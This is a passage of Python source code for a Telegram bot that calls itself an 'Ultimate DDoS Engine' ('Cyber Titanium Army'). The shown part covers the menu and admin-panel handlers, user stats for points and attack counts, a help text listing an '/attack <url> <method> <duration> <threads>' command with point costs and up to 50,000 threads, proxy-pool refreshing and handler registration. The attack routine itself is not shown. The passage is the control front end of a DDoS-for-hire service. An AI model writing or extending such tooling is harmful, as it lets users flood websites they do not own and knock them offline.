                f"Your link:\n"
                f"`https://t.me/{context.bot.username}?start={user_id}`",
                parse_mode="Markdown"
            )
        elif data == "resources":
            stats = self.proxy_manager.get_stats()
            await query.edit_message_text(
                f"🌐 *Resources*\n\n"
                f"🌐 Proxies: {stats['total']:,}\n"
                f"🔄 Last Update: {stats['last_update']}",
                parse_mode="Markdown"
            )
        elif data == "admin":
            if query.from_user.id in ADMIN_IDS:
                keyboard = [
                    [InlineKeyboardButton("📊 Stats", callback_data="admin_stats")],
                    [InlineKeyboardButton("🔄 Refresh", callback_data="admin_refresh")],
                    [InlineKeyboardButton("🔙 Back", callback_data="back")]
                ]
                await query.edit_message_text(
                    "⚙️ *Admin Panel*",
                    parse_mode="Markdown",
                    reply_markup=InlineKeyboardMarkup(keyboard)
                )
        elif data == "admin_stats":
            stats = self.proxy_manager.get_stats()
            await query.edit_message_text(
                f"📊 *Bot Statistics*\n\n"
                f"🌐 Proxies: {stats['total']:,}\n"
                f"🔄 Last Update: {stats['last_update']}",
                parse_mode="Markdown"
            )
        elif data == "admin_refresh":
            await query.edit_message_text("🔄 Refreshing proxies...")
            self.proxy_manager.load_all_proxies()
            stats = self.proxy_manager.get_stats()
            await query.edit_message_text(
                f"✅ *Refresh Complete*\n\n"
                f"🌐 Proxies: {stats['total']:,}",
                parse_mode="Markdown"
            )
        elif data == "back":
            await self.start(update, context)
    
    async def stats_command(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        user_id = update.effective_user.id
        conn = sqlite3.connect(DB_PATH)
        c = conn.cursor()
        c.execute("SELECT points, attack_count FROM users WHERE user_id=?", (user_id,))
        stats = c.fetchone()
        conn.close()
        
        proxy_stats = self.proxy_manager.get_stats()
        
        await update.message.reply_text(
            f"📊 *Your Stats*\n\n"
            f"⭐ Points: {stats[0] if stats else 0}\n"
            f"💥 Attacks: {stats[1] if stats else 0}\n\n"
            f"🌐 *Proxy Stats*\n"
            f"Total: {proxy_stats['total']:,}\n"
            f"Active: {proxy_stats['active']:,}",
            parse_mode="Markdown"
        )
    
    async def help_command(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        proxy_stats = self.proxy_manager.get_stats()
        await update.message.reply_text(
            f"📚 *Commands*\n\n"
            "/start - Start bot\n"
            "/help - Help\n"
            "/attack <url> <method> <duration> <threads> - Start attack\n"
            "/stats - Your stats\n"
            "/balance - Check points\n"
            "/referral - Get referral link\n\n"
            f"🌐 *Proxy Stats*\n"
            f"Total: {proxy_stats['total']:,}\n"
            f"Active: {proxy_stats['active']:,}\n\n"
            f"💀 *Attack Cost:* 10 points\n"
            f"⚡ *Max Duration:* 3600s\n"
            f"🧵 *Max Threads:* 50,000",
            parse_mode="Markdown"
        )

def main():
    bot = CyberTitaniumBot()
    app = Application.builder().token(BOT_TOKEN).build()
    
    app.add_handler(CommandHandler("start", bot.start))
    app.add_handler(CommandHandler("help", bot.help_command))
    app.add_handler(CommandHandler("attack", bot.attack_command))
    app.add_handler(CommandHandler("stats", bot.stats_command))
    app.add_handler(CallbackQueryHandler(bot.button_handler))
    
    print("🔥 Cyber Titanium Army - Ultimate DDoS Engine")
    print(f"🌐 Proxy IPs Loaded: {bot.proxy_manager.get_stats()['total']:,}")
    print("⚡ 50+ Attack Vectors Available")
    print("🔒 Admin Panel Ready")
    
    app.run_polling(allowed_updates=Update.ALL_TYPES)

if __name__ == "__main__":
    main()
